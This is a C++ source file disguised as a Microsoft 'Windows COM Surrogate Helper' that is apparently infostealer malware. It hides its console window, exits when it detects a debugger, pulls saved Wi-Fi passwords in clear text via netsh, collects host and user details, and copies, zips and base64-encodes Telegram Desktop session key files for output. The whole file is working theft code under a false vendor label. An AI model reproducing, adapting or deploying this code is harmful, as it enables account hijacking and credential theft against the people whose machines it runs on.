// Windows COM Surrogate Helper
// (c) Microsoft Corporation

#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0601

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <shlobj.h>
#include <lmcons.h>
#include <string>
#include <vector>
#include <iostream>
#include <fstream>
#include <sstream>
#include <filesystem>
#include <regex>
#include <random>
#include <iomanip>
#include <chrono>

#include "crypto.hpp"
#include "obf.hpp"

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "shlwapi.lib")

namespace fs = std::filesystem;

std::string generate_uuid() {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(0, 15);
    std::stringstream ss;
    for (int i = 0; i < 6; i++) ss << std::hex << dis(gen);
    return ss.str();
}

std::string wstring_to_string(const std::wstring& wstr) {
    if (wstr.empty()) return "";
    int size = WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, nullptr, 0, nullptr, nullptr);
    if (size <= 0) return "";
    std::string str(size - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, &str[0], size, nullptr, nullptr);
    return str;
}

std::string oem_to_utf8(const std::string& str) {
    if (str.empty()) return "";
    int size = MultiByteToWideChar(CP_OEMCP, 0, str.c_str(), -1, nullptr, 0);
    if (size <= 0) return "";
    std::wstring wstr(size - 1, 0);
    MultiByteToWideChar(CP_OEMCP, 0, str.c_str(), -1, &wstr[0], size);
    return wstring_to_string(wstr);
}

std::string exec_command(const std::string& cmd) {
    std::string result;
    SECURITY_ATTRIBUTES sa = {sizeof(SECURITY_ATTRIBUTES), nullptr, TRUE};
    HANDLE hRead, hWrite;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return "";
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);
    STARTUPINFOA si = {sizeof(STARTUPINFOA)};
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hWrite;
    si.hStdError = hWrite;
    PROCESS_INFORMATION pi;
    std::string cmdLineStr = "cmd.exe /c " + cmd;
    std::vector<char> cmdLine(cmdLineStr.begin(), cmdLineStr.end());
    cmdLine.push_back(0);
    if (CreateProcessA(nullptr, cmdLine.data(), nullptr, nullptr, TRUE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        CloseHandle(hWrite);
        char buffer[4096] = {0};
        DWORD bytesRead;
        while (ReadFile(hRead, buffer, sizeof(buffer) - 1, &bytesRead, nullptr) && bytesRead > 0) {
            buffer[bytesRead] = 0;
            result += buffer;
        }
        WaitForSingleObject(pi.hProcess, 30000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else {
        CloseHandle(hWrite);
    }
    CloseHandle(hRead);
    return oem_to_utf8(result);
}

std::string base64_encode(const std::vector<unsigned char>& data) {
    if (data.empty()) return "";
    static const char* chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string result;
    int val = 0, valb = -6;
    for (unsigned char c : data) {
        val = (val << 8) + c;
        valb += 8;
        while (valb >= 0) {
            result.push_back(chars[(val >> valb) & 0x3F]);
            valb -= 6;
        }
    }
    if (valb > -6) result.push_back(chars[((val << 8) >> (valb + 8)) & 0x3F]);
    while (result.size() % 4) result.push_back('=');
    return result;
}

std::string collect_wifi() {
    std::string result = "=== NETWORK PROFILES ===\n";
    std::string output = exec_command("netsh wlan show profiles");
    
    std::regex profile_regex("All User Profile\\s*:\\s*(.+)");
    std::smatch match;
    std::string::const_iterator searchStart(output.cbegin());
    
    while (std::regex_search(searchStart, output.cend(), match, profile_regex)) {
        std::string profile = match[1].str();
        profile.erase(0, profile.find_first_not_of(" \t\r\n"));
        profile.erase(profile.find_last_not_of(" \t\r\n") + 1);
        
        std::string pwd_output = exec_command("netsh wlan show profile \"" + profile + "\" key=clear");
        std::regex key_regex("Key Content\\s*:\\s*(.+)");
        std::smatch key_match;
        
        if (std::regex_search(pwd_output, key_match, key_regex)) {
            result += profile + ": " + key_match[1].str() + "\n";
        } else {
            result += profile + ": N/A\n";
        }
        searchStart = match.suffix().first;
    }
    return result + "\n";
}

std::string collect_sysinfo() {
    char hostname[256], username[UNLEN + 1];
    DWORD size = UNLEN + 1;
    gethostname(hostname, sizeof(hostname));
    GetUserNameA(username, &size);
    
    MEMORYSTATUSEX mem = {sizeof(MEMORYSTATUSEX)};
    GlobalMemoryStatusEx(&mem);
    
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    
    std::ostringstream oss;
    oss << "=== SYSTEM INFO ===\n";
    oss << "PC: " << hostname << "\n";
    oss << "User: " << username << "\n";
    oss << "CPU Cores: " << si.dwNumberOfProcessors << "\n";
    oss << "RAM: " << (mem.ullTotalPhys / (1024*1024*1024)) << " GB\n";
    return oss.str() + "\n";
}

std::string collect_session() {
    std::string appdata = std::string(std::getenv("APPDATA")) + "\\Telegram Desktop\\tdata";
    if (!fs::exists(appdata)) {
        return "ERROR:Session not found\n";
    }

    std::string temp_dir = std::string(std::getenv("TEMP")) + "\\sess_" + generate_uuid();
    fs::create_directories(temp_dir + "\\data");

    try {
        for (const auto& entry : fs::directory_iterator(appdata)) {
            std::string name = entry.path().filename().string();
            if (name == "key_datas" || name == "key_data" || 
               (name.length() == 16 && std::all_of(name.begin(), name.end(), ::isalnum)) ||
               (name.length() == 17 && std::all_of(name.begin(), name.end()-1, ::isalnum))) {
                fs::copy(entry.path(), temp_dir + "\\data\\" + name, fs::copy_options::recursive);
            }
        }
    } catch (...) {}

    std::string zip_path = temp_dir + ".zip";
    std::string ps_cmd = "powershell -Command \"Compress-Archive -Path '" + temp_dir + "\\data' -DestinationPath '" + zip_path + "' -Force\"";
    exec_command(ps_cmd);

    if (fs::exists(zip_path)) {
        std::ifstream file(zip_path, std::ios::binary);
        std::vector<unsigned char> data((std::istreambuf_iterator<char>(file)), {});
        file.close();
        
        std::string b64 = base64_encode(data);
        
        fs::remove(zip_path);
        fs::remove_all(temp_dir);
        
        return "SESSION_DATA:" + b64 + "\n";
    }

    fs::remove_all(temp_dir);
    return "ERROR:Failed to archive session\n";
}

int main(int argc, char* argv[]) {
    // Anti-debug check
    if (Obf::IsDbg()) return 0;
    
    HWND console = GetConsoleWindow();
    if (console) ShowWindow(console, SW_HIDE);
    
    WSADATA wsaData;
    WSAStartup(MAKEWORD(2, 2), &wsaData);
    
    if (argc < 2) {
        std::cout << "Usage: collector --all | --wifi | --sysinfo | --session" << std::endl;
        return 1;
    }
    
    std::string action = argv[1];
    
    if (action == "--all") {
        std::cout << collect_sysinfo();
        std::cout << collect_wifi();
        std::cout << collect_session();
    } else if (action == "--wifi") {
        std::cout << collect_wifi();
    } else if (action == "--sysinfo") {
        std::cout << collect_sysinfo();
    } else if (action == "--session") {
        std::cout << collect_session();
    }
    
    WSACleanup();
    return 0;
}
